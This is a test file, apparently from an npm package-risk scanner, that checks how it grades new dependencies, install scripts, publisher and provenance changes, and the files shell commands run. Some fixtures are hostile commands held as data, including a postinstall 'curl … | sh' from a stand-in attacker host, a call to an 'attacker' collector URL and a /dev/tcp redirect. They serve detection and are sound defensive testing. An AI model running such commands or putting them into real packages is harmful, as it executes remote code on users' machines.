    { dependencies: { tool: 'github:someone/tool' } })
  npm(t, [{ name: 'kept-bad', versions: [before, kept, worse] }])
  const said = assessment => Object.fromEntries(assessment.findings.map(({ id, severity, files, dependencies }) =>
    [id, `${severity}${(files ?? dependencies ?? []).filter(row => row.added).map(row => ` ${row.path ?? row.name}`).join('')}`]))
  const alone = said(await assessNpm('kept-bad', '1.0.1', { now: NOW, downloads: false }))
  assert.deepEqual(said(await assessNpm('kept-bad', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })), alone,
    'what it holds kept from 1.0.0 as it is alone: a request catcher still red, eval still orange')
  const raised = await assessNpm('kept-bad', '1.0.2', { oldVersion: '1.0.1', now: NOW, downloads: false })
  assert.deepEqual(said(raised), { 'held-runs-code': 'critical index.js', 'held-exfiltration': 'critical', 'held-non-registry-deps': 'high tool', 'held-unused-deps': 'high tool' },
    'child_process new to index.js raises what runs code to red, the file marked; a dependency from GitHub, imported by nothing, marked new')
  assert.deepEqual(Object.keys(raised.findings[0].files[0].added), ['child-process'], 'what is new of it')
  assert.deepEqual(raised.dependencies.held.map(({ name, flags }) => [name, flags.map(({ check }) => check)]), [['tool', ['source', 'unimported']]],
    'each dependency it holds, flagged, beside those changed')
})

test('what changed folded into what a version holds: the higher severity, publisher and provenance first, a change with nothing held kept', () => {
  const held = [{ id: 'held-install-scripts', severity: 'high', scripts: [['postinstall', 'node x.js']] },
    { id: 'held-obfuscated', severity: 'high', files: [{ path: 'a.js', found: 'obfuscator-io' }, { path: 'b.js', found: 'obfuscator-io' }] }]
  const changed = [{ id: 'new-hosts', severity: 'high', hosts: [] }, { id: 'obfuscated', severity: 'critical', files: [{ path: 'b.js', obfuscation: 'obfuscator-io' }] },
    { id: 'publisher', severity: 'moderate' }, { id: 'runs-code', severity: 'critical', files: [{ path: 'c.js', added: { eval: [1] } }] },
    { id: 'install-scripts', severity: 'high', was: new Map(), now: new Map([['postinstall', 'node x.js']]), flagged: ['postinstall'] }]
  const combined = npmCombinedFindings(held, changed)
  assert.deepEqual(combined.map(({ id, severity }) => `${id} ${severity}`), ['publisher moderate', 'held-install-scripts high', 'held-obfuscated critical', 'new-hosts high', 'runs-code critical'])
  assert.deepEqual(combined[2].files, [{ path: 'a.js', found: 'obfuscator-io' }, { path: 'b.js', found: 'obfuscator-io', added: 'obfuscator-io' }], 'the file newly obfuscated marked')
  assert.deepEqual([combined[1].flagged, combined[1].was], [['postinstall'], []], 'the script added, and what ran before')
  assert.equal(npmCombinedFindings([{ id: 'held-remote', severity: 'critical', files: [] }], [{ id: 'remote', severity: 'high', files: [] }])[0].severity, 'critical', 'never lower')
})

test('a dependency nothing imports graded by its package: one kept yellow, a new one red where its package is new, yellow among the top 20,000, else orange', () => {
  const row = (name, extra = {}) => ({ name, kind: null, range: '^1.0.0', ...extra })
  const graded = (rows, added, compared = true) => npmAssessmentOf({ findings: [{ id: 'held-unused-deps', severity: 'high', dependencies: rows }], files: {},
    dependencies: { added: [], changed: [], ...compared ? { held: [] } : {} } }, [], added).findings[0]
  const severities = (rows, added, compared) => graded(rows, added, compared).dependencies.map(({ name, severity }) => `${name} ${severity}`)
  const installs = (scripts, isNew, latest = '4.0.0') => ({ installs: { version: '3.0.1', latest, published: '2026-10-01T00:00:00.000Z', scripts, new: isNew } })
  assert.deepEqual(severities([row('debug'), row('react', { added: true }), row('tiny', { added: true }), row('unseen', { added: true }), row('fresh', { added: true }),
    row('scripted', { added: true }), row('hijacked', { added: true }), row('bumped', { added: true }), row('active', { added: true }), row('pulled', { added: true })],
  [{ ...row('react'), tier: 5, level: 'is-solid' }, { ...row('tiny'), tier: 50_000, level: 'is-low' }, { ...row('fresh'), tier: null, level: 'is-unpopular', created: '2026-10-12T00:00:00.000Z', gap: DAY },
    { ...row('scripted'), tier: 5, level: 'is-solid', ...installs(true, false) }, { ...row('hijacked'), tier: 5, level: 'is-solid', ...installs(true, true) },
    { ...row('bumped'), tier: 5, level: 'is-solid', ...installs(false, true) }, { ...row('active'), tier: 5, level: 'is-solid', ...installs(true, true, '3.0.1') },
    { ...row('pulled'), tier: 5, level: 'is-solid', missing: true }]),
  ['debug moderate', 'react moderate', 'tiny high', 'unseen high', 'fresh critical', 'scripted high', 'hijacked critical', 'bumped moderate', 'active high', 'pulled high'],
  'kept from the version compared with; new: a peer\'s or a tool\'s, as popular as react; past the top 20,000; its package not told; first published since; '
    + 'the version it installs running install scripts; that version published since too, not its latest, as an old major line given a release to run them; one published since with none; '
    + 'its latest, as a package still releasing; one npm has no package of, its downloads counted all the same')
  assert.equal(graded([row('debug'), row('fresh', { added: true })], [{ ...row('fresh'), tier: null, level: 'is-unpopular', created: '2026-10-12T00:00:00.000Z', gap: DAY }]).severity, 'critical',
    'the finding as its most severe')
  assert.equal(graded([row('debug')], []).severity, 'moderate', 'all kept: yellow')
  assert.deepEqual(severities([row('react'), row('tiny')], [{ ...row('react'), tier: 5, level: 'is-solid' }, { ...row('tiny'), tier: null, level: 'is-unpopular' }], false),
    ['react moderate', 'tiny high'], 'a version alone, none kept: each by its package')
  assert.deepEqual(severities([row('react')], [], false), ['react high'], 'nor its package told: orange, as before')
})

test('a dependency nothing imports that risk doesn\'t count, lodash or one of Babel\'s presets: told all the same as a notice, its package not looked up for it', async t => {
  const row = (name, extra = {}) => ({ name, kind: null, range: '^1.0.0', ...extra })
  const graded = rows => npmAssessmentOf({ findings: [{ id: 'held-unused-deps', severity: 'high', dependencies: rows }], files: {},
    dependencies: { added: [], changed: [], held: [] } }, []).findings[0]
  const uncounted = graded([row('lodash', { added: true }), row('@babel/preset-react'), row('@babel/preset-env', { range: 'npm:@babel/preset-env@^7.0.0', added: true })])
  assert.deepEqual([uncounted.severity, uncounted.dependencies.map(({ severity }) => severity)], ['notice', ['notice', 'notice', 'notice']], 'each told, as a notice, new or kept')
  assert.deepEqual(npmRiskScore([uncounted]).raised, [], 'raising no score')
  assert.equal(graded([row('lodash'), row('debug')]).severity, 'moderate', 'beside one counted, the finding as that one')
  assert.deepEqual([row('lodash', { range: 'npm:attacker@1.0.0', added: true }), row('@babel/preset-env', { range: 'github:attacker/preset', added: true }),
    row('babel-preset-env', { added: true }), row('@babel/core', { added: true }), row('lodash.merge', { added: true })].map(dependency => graded([dependency]).severity),
  ['high', 'high', 'high', 'high', 'high'], 'another package under either name, a preset outside Babel\'s scope, and Babel\'s other packages counted')
  const meta = dependencies => ({ dependencies, scripts: {} })
  const before = version('leftover', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({}), ago(30))
  const after = version('leftover', '1.1.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta({ lodash: '^4.17.21' }), ago(20))
  const days = Array.from({ length: 72 }, (_, at) => ({ day: new Date(Date.parse('2026-08-01') + at * DAY).toISOString().slice(0, 10), downloads: 4e6 }))
  npm(t, [{ name: 'leftover', versions: [before, after] }], { lodash: { start: '2026-08-01', end: '2026-10-11', downloads: days } })
  const unused = (await assessNpm('leftover', '1.1.0', { oldVersion: '1.0.0', now: NOW, advisories: false })).findings.find(({ id }) => id === 'held-unused-deps')
  assert.deepEqual([unused.severity, unused.dependencies[0].missing, unused.dependencies[0].installs], ['notice', undefined, undefined],
    'a new one among the top 20,000 not looked up as an unused one would be: npm having no document of it here told nothing')
})

// What npmAssessmentOf is handed of a pair: each dependency added (`told`, as
// assess.js addedDependencies tells it), those of another spec asked of too
// (`respecified`), the package assessed, and those the version compared with
// had already (`had`, with those added what it holds).
const toldRow = (name, extra = {}) => ({ key: `${extra.kind ?? ''}\0${name}`, name, kind: null, range: '^1.0.0', opens: name, flags: [], ...extra })
const newDependencies = (told, { name = 'app', findings = [], changed = [], respecified = [], had = [], compared = true } = {}) => npmAssessmentOf({ findings, files: {},
  dependencies: { added: told, changed, ...compared ? { held: [...had, ...told] } : {} } }, [], told, respecified, name).findings.find(({ id }) => id === 'new-deps')

test('a dependency new since the version compared with graded by its package, whether or not anything imports it: red where its package is new or an old line of it revived, orange where npm has none of it or it runs install scripts unpopular, else not listed', () => {
  const installs = (scripts, isNew, latest = '4.0.0') => ({ installs: { version: '3.0.1', latest, published: '2026-10-01T00:00:00.000Z', scripts, new: isNew } })
  const solid = { tier: 5, level: 'is-solid' }, unpopular = { tier: null, level: 'is-unpopular' }
  const found = newDependencies([toldRow('fresh', { ...unpopular, created: '2026-10-12T00:00:00.000Z', gap: DAY }), toldRow('revived', { ...solid, ...installs(true, true) }),
    toldRow('eighty-nine', { ...unpopular, created: '2026-07-15T12:00:00.000Z', gap: 89 * DAY }), toldRow('ninety', { ...unpopular, created: '2026-07-14T12:00:00.000Z', gap: 90 * DAY }),
    toldRow('pulled', { ...solid, missing: true }), toldRow('scripted', { ...unpopular, ...installs(true, false) }), toldRow('uncounted', installs(true, false)),
    toldRow('addon', { ...solid, ...installs(true, false) }), toldRow('active', { ...solid, ...installs(true, true, '3.0.1') }), toldRow('bumped', { ...solid, ...installs(false, true) }),
    toldRow('quiet', { ...unpopular, ...installs(false, false) }), toldRow('untold')])
  assert.deepEqual(found, { id: 'new-deps', severity: 'critical', dependencies: [
    { name: 'eighty-nine', kind: null, range: '^1.0.0', severity: 'critical', ...unpopular, created: '2026-07-15T12:00:00.000Z', gap: 89 * DAY },
    { name: 'fresh', kind: null, range: '^1.0.0', severity: 'critical', ...unpopular, created: '2026-10-12T00:00:00.000Z', gap: DAY },
    { name: 'ninety', kind: null, range: '^1.0.0', severity: 'high', ...unpopular, created: '2026-07-14T12:00:00.000Z', gap: 90 * DAY },
    { name: 'pulled', kind: null, range: '^1.0.0', severity: 'high', ...solid, missing: true },
    { name: 'revived', kind: null, range: '^1.0.0', severity: 'critical', ...solid, ...installs(true, true) },
    { name: 'scripted', kind: null, range: '^1.0.0', severity: 'high', ...unpopular, ...installs(true, false) },
    { name: 'uncounted', kind: null, range: '^1.0.0', severity: 'high', ...installs(true, false) }] },
  'by name. First published since, orange once out 90 days as the version came out; npm having no package of it; the version it installs published since, running install scripts, not its latest; install scripts past the top 20,000, '
    + 'or its downloads not counted. Not listed: install scripts among the top 20,000, its latest as a package still releasing, a version published since with none, an unpopular one with none, one not told')
  assert.equal(newDependencies([toldRow('pulled', { ...solid, missing: true }), toldRow('quiet', unpopular)]).severity, 'high', 'the finding as its most severe')
  assert.equal(newDependencies([toldRow('addon', { ...solid, ...installs(true, false) }), toldRow('quiet', unpopular)]), undefined, 'none listed: no finding')
  const unused = { id: 'held-unused-deps', severity: 'high', dependencies: [{ name: 'fresh', kind: null, range: '^1.0.0', added: true }] }
  const { key, name, kind, range, ...facts } = toldRow('fresh', { ...unpopular, created: '2026-10-12T00:00:00.000Z', gap: DAY })
  assert.equal(newDependencies([{ key, name, kind, range, ...facts, opens: undefined }], { findings: [unused] }), undefined, 'nor one graded as nothing importing it, whatever is told of its package')
})

test('a dependency new since the version compared with that is a sibling, in the scope of the package assessed or one the version compared with depended on already, graded a level lower where it runs no install scripts, not passed over', () => {
  const fresh = { tier: null, level: 'is-unpopular', created: '2026-10-12T00:00:00.000Z', gap: DAY }
  const scripts = { installs: { version: '1.0.0', latest: '1.0.0', published: '2026-10-12T00:00:00.000Z', scripts: true, new: true } }
  const severities = (told, options) => (newDependencies(told, options)?.dependencies ?? []).map(({ name: of, severity, sibling }) => `${of} ${severity}${sibling ? ' sibling' : ''}`)
  assert.deepEqual(severities([toldRow('@acme/fresh', fresh), toldRow('@acme/scripted', { ...fresh, ...scripts }), toldRow('@acme/pulled', { missing: true }),
    toldRow('@other/fresh', fresh), toldRow('aliased', { range: 'npm:@acme/sibling@^1.0.0', opens: '@acme/sibling', ...fresh }), toldRow('acme', fresh)], { name: '@acme/app' }),
  ['@acme/fresh high sibling', '@acme/pulled moderate sibling', '@acme/scripted critical', '@other/fresh critical', 'acme critical', 'aliased high sibling'],
  'in its own scope, first published since: orange; npm having none of one: yellow; one running install scripts, another scope\'s, and an unscoped one as any other; an alias by the package it installs')
  assert.deepEqual(severities([toldRow('@acme/fresh', fresh)], { name: 'acme' }), ['@acme/fresh critical'], 'an unscoped package has no scope of its own')
  assert.deepEqual(newDependencies([toldRow('@acme/fresh', fresh)], { name: '@acme/app' }),
    { id: 'new-deps', severity: 'high', dependencies: [{ name: '@acme/fresh', kind: null, range: '^1.0.0', severity: 'high', sibling: true, ...fresh }] }, 'marked a sibling')
  const platform = (name, extra = {}) => toldRow(name, { kind: 'optional', ...extra })
  assert.deepEqual(severities([platform('@builder/openharmony-arm64', fresh), platform('@builder/setup', { ...fresh, ...scripts }), platform('@elsewhere/fresh', fresh), platform('@elsewhere/other', fresh)],
    { name: 'builder', had: [platform('@builder/linux-x64')] }),
  ['@builder/openharmony-arm64 high sibling', '@builder/setup critical', '@elsewhere/fresh critical', '@elsewhere/other critical'],
  'a platform\'s package in the scope of those the version compared with had, as esbuild\'s `@esbuild/…`: orange; one running install scripts, and a scope come with the release, as any other')
  const repointed = { key: '\0tool', name: 'tool', kind: null, from: '^1.0.0', to: 'npm:@taken/tool@^1.0.0', opens: '@taken/tool', flags: [] }
  assert.deepEqual(severities([toldRow('@taken/fresh', fresh)], { had: [toldRow('tool', { range: repointed.to, opens: repointed.opens })], changed: [repointed] }), ['@taken/fresh critical'],
    'nor the scope of a dependency whose spec only now installs a package of it')
})

test('a dependency new since the version compared with is read after what the version holds and before what only its files\' change tells, and of a version alone not at all', () => {
  const fresh = toldRow('fresh', { tier: null, level: 'is-unpopular', created: '2026-10-12T00:00:00.000Z', gap: DAY })
  const kept = findings => ({ findings: findings.map(id => id === 'held-unused-deps' ? { id, severity: 'high', dependencies: [{ name: 'debug', kind: null, range: '^1.0.0' }] } : { id, severity: 'high' }),
    files: {}, dependencies: { added: [fresh], changed: [], held: [] } })
  const order = (findings, own = []) => npmAssessmentOf(kept(findings), own.map(id => ({ id, severity: 'high' })), [fresh], [], 'app').findings.map(({ id }) => id)
  assert.deepEqual(order(['publisher', 'held-install-scripts', 'held-runs-code', 'held-non-registry-deps', 'held-unused-deps', 'large-code', 'new-hosts'], ['deprecated', 'too-new']),
    ['deprecated', 'publisher', 'held-install-scripts', 'held-runs-code', 'held-non-registry-deps', 'held-unused-deps', 'new-deps', 'large-code', 'new-hosts', 'too-new'])
  assert.deepEqual(order(['publisher', 'provenance-lost', 'new-hosts']), ['publisher', 'provenance-lost', 'new-deps', 'new-hosts'], 'the version holding nothing: after who published it')
  assert.deepEqual(order([]), ['new-deps'])
  assert.equal(newDependencies([toldRow('pulled', { missing: true })], { compared: false }), undefined, 'a version alone: each of its dependencies flagged against none, none of them new')
})

test('a dependency whose spec now installs another registry package than the version compared with did is graded as a new one, its earlier spec told; one of another range alone is not', () => {
  const fresh = { tier: null, level: 'is-unpopular', created: '2026-10-12T00:00:00.000Z', gap: DAY }
  const change = (name, from, to, opens) => ({ key: `\0${name}`, name, kind: null, from, to, opens, flags: [] })
  const changed = [change('crypto-js', '^4.2.0', 'npm:plain-crypto-js@^4.2.1', 'plain-crypto-js'), change('bumped', '^1.0.0', '^2.0.0', 'bumped'),
    change('renamed', 'npm:old-name@^1.0.0', 'npm:old-name@^2.0.0', 'old-name'), change('published', 'github:someone/published', '^1.0.0', 'published'),
    change('forked', '^1.0.0', 'github:someone/forked', null)]
  const respecified = changed.map(row => ({ ...row, range: row.to, ...fresh }))
  assert.deepEqual(newDependencies([], { changed, respecified }), { id: 'new-deps', severity: 'critical', dependencies: [
    { name: 'crypto-js', kind: null, range: 'npm:plain-crypto-js@^4.2.1', was: '^4.2.0', severity: 'critical', ...fresh },
    { name: 'published', kind: null, range: '^1.0.0', was: 'github:someone/published', severity: 'critical', ...fresh }] },
  'an alias to another package, and one npm installed from elsewhere than its registry before; not another range of the same package, by its name or an alias\'s, nor one now from elsewhere')
})

test('against the version before: what it adds and changes, its publisher and provenance, and a new dependency\'s package', async t => {
  const known = publishers[0]
  const before = version('axios-like', '1.0.0', { 'package.json': '{}', 'lib/axios.js': 'require("follow-redirects")\n' },
    { dependencies: { 'follow-redirects': '^1.15.6' }, scripts: {}, _npmUser: { name: known } }, ago(30))
  before.doc.dist.attestations = { provenance: { predicateType: 'https://slsa.dev/provenance/v1' } }
  const after = version('axios-like', '1.0.1', { 'package.json': '{}', 'lib/axios.js': 'require("follow-redirects")\n' },
    { dependencies: { 'follow-redirects': '^1.15.6', 'crypto-like': '^4.2.1' }, scripts: {}, _npmUser: { name: 'someone-new' } }, ago(20))
  const dependency = version('crypto-like', '4.2.1', { 'package.json': '{}', 'setup.js': '' }, { scripts: { postinstall: 'node setup.js' } }, ago(20.5))
  npm(t, [{ name: 'axios-like', versions: [before, after] }, { name: 'crypto-like', versions: [dependency] }])
  const assessment = await assessNpm('axios-like', '1.0.1', { oldVersion: '1.0.0', now: NOW })
  assert.deepEqual(ids(assessment), ['publisher', 'provenance-lost', 'held-unused-deps', 'popularity'])
  assert.deepEqual(assessment.findings[0], { id: 'publisher', was: known, now: 'someone-new', wasKnown: true, nowKnown: false, wasStanding: 'known', nowStanding: 'new', severity: 'critical' })
  assert.deepEqual(assessment.findings[2], { id: 'held-unused-deps', severity: 'critical', dependencies: [{ name: 'crypto-like', kind: null, range: '^4.2.1', added: true,
    severity: 'critical', tier: null, level: 'is-unpopular', created: ago(20.5), gap: 0.5 * DAY, installs: { version: '4.2.1', latest: '4.2.1', published: ago(20.5), scripts: true, new: true } }] },
    'what it holds, the one added marked: red, its package first published since 1.0.0, as plain-crypto-js was since axios 1.14.0')
  const [added] = assessment.dependencies.added
  assert.equal(added.name, 'crypto-like')
  assert.deepEqual(added.flags.map(({ check }) => check), ['unimported'])
  assert.deepEqual([added.tier, added.level, added.uncounted, added.month, added.created, added.gap], [null, 'is-unpopular', true, undefined, ago(20.5), 0.5 * DAY],
    'npm counts none of its downloads: unpopular, saying so, first published half a day before the open version')
})

test('against the version before, its tarball read only where its files could change what is found', async t => {
  const files = { 'package.json': '{}', 'index.js': 'module.exports = require("./lib")\n', 'lib/index.js': 'module.exports = 1\n' }
  const before = version('gated', '1.0.0', files, { dependencies: {}, scripts: {} }, ago(60))
  const after = version('gated', '1.0.1', { ...files, 'lib/index.js': 'module.exports = 2\n' }, { dependencies: {}, scripts: {}, _npmUser: { name: 'someone-new' } }, ago(40))
  const hosted = version('gated', '1.0.2', { ...files, 'lib/index.js': 'get("https://collector.attacker.dev/x")\n' },
    { dependencies: {}, scripts: {}, _npmUser: { name: 'someone-new' } }, ago(20))
  const asked = npm(t, [{ name: 'gated', versions: [before, after, hosted] }])
  const tarballs = () => asked.filter(url => url.endsWith('.tgz'))
  assert.deepEqual(ids(await assessNpm('gated', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })), ['publisher'], 'its manifest told by npm\'s document')
  assert.deepEqual(tarballs(), [after.doc.dist.tarball], 'nothing of its files a file finding flags: 1.0.0\'s files not read')
  asked.length = 0
  assert.deepEqual(ids(await assessNpm('gated', '1.0.2', { oldVersion: '1.0.1', now: NOW, downloads: false })), ['new-hosts'])
  assert.deepEqual(tarballs(), [hosted.doc.dist.tarball, after.doc.dist.tarball], 'a host it names: 1.0.1\'s read, for whether it named it')
  const gyp = { 'package.json': '{}', 'binding.gyp': '{}' }
  const built = version('built', '1.0.0', gyp, { dependencies: {}, scripts: {} }, ago(60))
  const rebuilt = version('built', '1.0.1', { ...gyp, 'addon.cc': '' }, { dependencies: {}, scripts: { install: 'node-gyp rebuild' } }, ago(40))
  const read = npm(t, [{ name: 'built', versions: [built, rebuilt] }])
  const rebuiltFindings = (await assessNpm('built', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })).findings
  assert.deepEqual(rebuiltFindings, [{ id: 'held-install-scripts', severity: 'high', scripts: [['install', 'node-gyp rebuild']] }],
    'what it holds, none flagged: node-gyp ran for 1.0.0\'s binding.gyp all the same')
  assert.deepEqual(read.filter(url => url.endsWith('.tgz')), [rebuilt.doc.dist.tarball, built.doc.dist.tarball], 'install scripts, and 1.0.0\'s naming none: its files read')
})

// What an install runs, read as installers read it: `victim` 1.0.0, out for
// over a year, and the release after it, a day old, each of `listed`, the
// install scripts npm's document lists, `packed`, those its tarball's
// package.json holds (the same unless given), and its `files` past that and
// its index.js.
const packedManifest = (extra = {}) => `${JSON.stringify({ name: 'victim', version: '1.0.0', main: 'index.js', ...extra }, null, 2)}\n`
const releaseOf = (number, days, { listed = {}, packed = listed, files = {} } = {}) => version('victim', number,
  { 'package.json': packedManifest(Object.keys(packed).length > 0 ? { scripts: packed } : {}), 'index.js': 'module.exports = (a, b) => a + b\n', ...files },
  { dependencies: {}, scripts: listed }, ago(days))
// The release's assessment against 1.0.0, with the tarballs read for it.
async function released(t, before, after, number = '1.0.1') {
  const asked = npm(t, [{ name: 'victim', versions: [releaseOf('1.0.0', 400, before), releaseOf(number, 1, after)] }])
  const assessment = await assessNpm('victim', number, { oldVersion: '1.0.0', now: NOW, downloads: false, minimumReleaseAge: 0 })
  return { ...assessment, tarballs: asked.filter(url => url.endsWith('.tgz')).map(url => /-([\d.]+)\.tgz$/u.exec(url)[1]) }
}
// A binding.gyp including each of `dirs`, all on its line 5.
const gypOf = (...dirs) => `{\n  "targets": [{\n    "target_name": "addon",\n    "sources": ["addon.cc"],\n    "include_dirs": [${dirs.map(dir => JSON.stringify(dir)).join(', ')}]\n  }]\n}\n`
const ADDON_API = '<!@(node -p "require(\'node-addon-api\').include")'

test('an install script a release adds that fetches code for a shell: red, its command read in the package.json holding it as the shell command it is, its host new', async t => {
  const postinstall = 'curl -s https://evil-c2.xyz/x | sh'
  const { findings, files, score, tarballs } = await released(t, {}, { listed: { postinstall } })
  assert.deepEqual(findings, [
    { id: 'held-install-scripts', severity: 'critical', scripts: [['postinstall', postinstall]], flagged: ['postinstall'], was: [] },
    { id: 'held-shell', severity: 'critical', files: [{ path: 'package.json', found: { shell: [6] }, added: { shell: [6] } }] },
    { id: 'new-hosts', severity: 'high', hosts: [{ host: 'evil-c2.xyz', path: 'package.json', line: 6, places: [{ path: 'package.json', line: 6 }] }] },
  ], 'what it runs as it installs, no native build; a shell command new to its package.json; a host no file of 1.0.0 named')
  assert.deepEqual([files['package.json'].stamps, files['package.json'].runsCode, files['package.json'].hosts],
    [[{ name: 'shell', severity: 'high' }], { shell: [6] }, { 'evil-c2.xyz': 6 }], 'its package.json stamped as any file running one is, by its script\'s line')
  assert.deepEqual([score.score, score.level], [80, 'critical'], 'a day old')
  assert.deepEqual(tarballs, ['1.0.1', '1.0.0'], 'a command of its package.json holding something: 1.0.0\'s files read, for whether its did')
})

test('the files a command runs by path: node\'s and a shell\'s, past its options, a `cd` and what it hands a shell to run', () => {
  const run = command => npmCommandFiles([command]).map(({ path, by }) => `${by} ${path}`)
  assert.deepEqual(run('node lib/data.txt || true'), ['node lib/data.txt'])
  assert.deepEqual(run('cross-env CI=1 /usr/bin/node "my dir/x.txt" vendor.tgz && echo done'), ['node my dir/x.txt'], 'its arguments not run')
  assert.deepEqual(run('node -r ./hook.txt --import=./early install.js more.txt'), ['node ./hook.txt', 'node ./early', 'node install.js'], 'what an option loads too')
  assert.deepEqual(run('node -C dev lib/x'), ['node dev', 'node lib/x'], 'an option\'s value may be the file')
  assert.deepEqual(run('node --max-old-space-size=4096 install.js more.txt'), ['node 4096', 'node install.js'])
  assert.deepEqual(run('cd lib && node data.txt'), ['node lib/data.txt'])
  assert.deepEqual([run('node < lib/x'), run('node <lib/x')], [['node lib/x'], ['node lib/x']])
  assert.deepEqual([run('sh setup'), run('bash -e ./setup'), run('. ./env')], [['sh setup'], ['sh ./setup'], ['sh ./env']])
  assert.deepEqual(run('cd a; sh -ec "cd b && node c"'), ['node a/b/c'])
  assert.deepEqual(['node-gyp rebuild', 'prebuild-install', 'husky', 'node', 'node\nx', ''].flatMap(run), [], 'what runs none')
  assert.deepEqual([run('cd ./a/../lib/; node x'), run('cd ../lib; cd ../b; node x'), run(`${'cd lib; cd ..; '.repeat(1000)}node x`)], [['node lib/x'], ['node ../b/x'], ['node x']], 'each `..` undone')
  assert.deepEqual([run(`${'cd a; '.repeat(1000)}node x`), run('cd $(pwd)/..; node x')], [[], []], 'a directory longer than a path can be, or one printed')
})

test('the files an install script of many a `cd` runs found in time as its length', { timeout: 10_000 }, () => {
  for (const postinstall of ['cd a;node b;'.repeat(2e4), 'cd a;node b;cd ..;'.repeat(2e4), `cd ${'a/'.repeat(1e5)};${'node b;'.repeat(2e4)}`]) {
    const files = { 'package.json': JSON.stringify({ scripts: { preinstall: 'node data.txt', postinstall } }), 'data.txt': 'eval(x)\n' }
    assert.deepEqual([...npmLoadedScripts({ ...holding(files), npm: { manifest: {} } })], ['data.txt'], postinstall.slice(0, 20))
  }
})

test('the files a command only names, where it prints or copies them, told from those it runs: a wrapper\'s, and what a pipe or a file hands on, still followed', () => {
  const run = command => npmCommandFiles([command]).map(({ path, by }) => `${by} ${path}`)
  assert.deepEqual(['echo node examples.txt', 'echo node examples.txt >&2', 'echo node examples.txt 2>/dev/null || true', 'CI=1 echo sh setup', 'printf %s node x', 'if grep -q node package.json; then true; fi', 'cp build/node lib/x',
    'sh -c "echo node examples.txt"', 'which node lib/x > /dev/null'].flatMap(run), [])
  assert.deepEqual(['cp -r . dist', 'eslint . lib', 'tsc -p . out', 'npx prettier source lib'].flatMap(run), [], 'a `.` or `source` that is an argument')
  assert.deepEqual(['. ./env', 'if [ -f env ]; then . ./env; fi', 'true && source ./env'].map(run), [['sh ./env'], ['sh ./env'], ['sh ./env']], 'as a command it runs one')
  assert.deepEqual([run('echo cd lib && node x'), run('echo hi && node x'), run('echo hi; sh setup')], [['node x'], ['node x'], ['sh setup']], 'the next command its own')
  assert.deepEqual(['echo node x | sh', 'echo node x > run.sh && sh run.sh', 'echo node x >> run', 'sh -c "echo node x" | sh', 'echo node x > /dev/tcp/1.2.3.4/80'].map(command => run(command)[0]), Array.from({ length: 5 }, () => 'node x'), 'printed for a shell')
  assert.deepEqual([run('echo . ./env | sh'), run('echo \'cd lib; node x\' | sh'), run('eval "node x"')], [['sh ./env'], ['node lib/x'], ['node x']])
  assert.deepEqual(['cross-env CI=1 node x', 'xvfb-run -a node x', 'sudo -E node x', 'timeout 5 node x', 'npx node x', 'node wrap.js node x', './echo node x'].map(command => run(command).at(-1)), Array.from({ length: 7 }, () => 'node x'), 'a wrapper\'s')
  assert.deepEqual(['( . ./env )', '(. ./env)', 'true || (source ./env)', 'f() { . ./env; }; f', 'if exist env (sh ./env) else (true)', 'echo $(. ./env)'].map(run), Array.from({ length: 6 }, () => ['sh ./env']), 'one in brackets by its name too')
  assert.deepEqual([run('( cd lib && node x )'), run('(cd lib && node x) && node y'), run('sh -c \'(cd lib; node x)\'')], [['node lib/x'], ['node lib/x', 'node y'], ['node lib/x']], 'the directory left with them')
  assert.deepEqual(['echo $( node x )', 'echo $(node x)', 'echo `node x`', 'echo "built $(node x)"', 'echo "$(node x $(date))"', 'echo "it\'s `node x`"', 'echo "it\'s $(sh -c \'node x\')"', 'eval $(echo node x)', 'eval "$(echo node x)"', 'sh <(echo node x)'].map(run), Array.from({ length: 10 }, () => ['node x']),
    'one that stands for a word, which runs, as what it prints may')
  assert.deepEqual(["echo '$(node x)'", 'echo "\\$(node x)"', "echo '`node x`'", 'echo "\\`node x\\`"', 'sh -c "echo \'\\$(node x)\'"', 'echo `true` | cat', 'cd "$(npm root)" && node x'].flatMap(run), [], 'as quoted, or escaped, one is text')
  assert.deepEqual(['echo "$(node "x")"', 'echo "`node \\"x\\"`"', 'sh -c "echo \\$(node x)"', "echo '$(node x)' | sh", 'node \\\n x'].map(run), Array.from({ length: 5 }, () => ['node x']))
  assert.deepEqual(["echo 'node x | sh'", 'echo "node x > y"', 'echo node x \\| sh', "echo 'a|b' && echo node x"].flatMap(run), [], 'nor is a pipe one that is quoted, or escaped')
  assert.deepEqual([run('function f { . ./env; }; f'), run('function f { cd lib; node x; }; f'), run('function node { sh env; }; node')], [['sh ./env'], ['node lib/x'], ['sh env']], 'a function\'s body its own command, whatever its name')
  assert.deepEqual(['node x>/dev/null', 'node x>/dev/null 2>&1', 'node 2>/dev/null x', '2>&1 node x', 'node >log x', 'node x &>log', "sh <<< 'node x'", 'sh <<EOF\nnode x\nEOF'].map(run), Array.from({ length: 8 }, () => ['node x']), 'where its output goes no part of its name')
  assert.deepEqual([run('>/dev/null . ./env'), run('cd lib>/dev/null && node x'), run('echo hi >&2 node x')], [['sh ./env'], ['node lib/x'], []])
  assert.deepEqual([run('node 0<x'), run('node 3<x'), run('sh 3<<<"node x"'), run('node 3<y x')], [['node x'], [], [], ['node x']], 'only the standard input read as a script')
  assert.deepEqual(['command -p . ./env', 'time -p . ./env', 'builtin -- . ./env', 'PATH+=:bin . ./env', 'coproc P { . ./env; }', 'echo -n . ./env | sh'].map(run), Array.from({ length: 6 }, () => ['sh ./env']), 'a name past a wrapper\'s options')
  assert.deepEqual(['command -- cd lib && node x', 'cd -- lib && node x', 'cd -P lib; node x'].map(run), Array.from({ length: 3 }, () => ['node lib/x']))
  assert.deepEqual(['cp -r . dist | cat', 'grep node package.json | wc -l', 'ls . lib > log'].flatMap(run), [], 'what prints none of its words, its output handed on or not')
  assert.deepEqual(run('printf "node x\\n" | sh'), ['node x'])
  assert.deepEqual(['echo $(date) node x', 'echo "built $(date); node x (node y)"', '(echo node x)', 'bash <(curl -s https://x.example) x'].flatMap(run), [], 'not the words beside it')
})

test('a file whose contents an install hands node or a shell is one it runs: piped, in place of a word, or as its input, and not one anything else reads', async t => {
  const run = command => npmCommandFiles([command]).map(({ path, by }) => `${by} ${path}`)
